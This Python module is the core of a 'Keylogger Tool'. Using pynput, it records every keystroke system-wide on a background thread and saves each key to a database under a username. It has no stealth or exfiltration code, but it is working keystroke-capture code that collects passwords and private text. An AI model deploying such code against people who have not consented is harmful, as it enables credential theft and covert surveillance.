"""
Keylogging module for Keylogger Tool
"""

import threading
from pynput import keyboard

class KeyLogger:
    def __init__(self, username, database, callback=None):
        self.username = username
        self.db = database
        self.callback = callback
        self.listener = None
        self.running = False
        self.key_count = 0
    
    def on_press(self, key):
        """Handle key press events"""
        try:
            # Convert key to string
            if hasattr(key, 'char') and key.char is not None:
                key_str = key.char
            else:
                # Special key
                key_str = f"[{str(key).replace('Key.', '')}]"
            
            # Save to database
            self.db.save_log(self.username, key_str)
            
            # Update count
            self.key_count += 1
            
            # Call callback if provided
            if self.callback:
                self.callback(key_str)
                
        except Exception as e:
            print(f"Error logging key: {e}")
    
    def start(self):
        """Start keylogging"""
        try:
            self.listener = keyboard.Listener(on_press=self.on_press)
            self.listener.daemon = True
            self.listener.start()
            self.running = True
            return True
        except Exception as e:
            print(f"Failed to start logger: {e}")
            return False
    
    def stop(self):
        """Stop keylogging"""
        if self.listener:
            self.listener.stop()
        self.running = False
    
    def get_count(self):
        """Get number of keys logged"""
        return self.key_count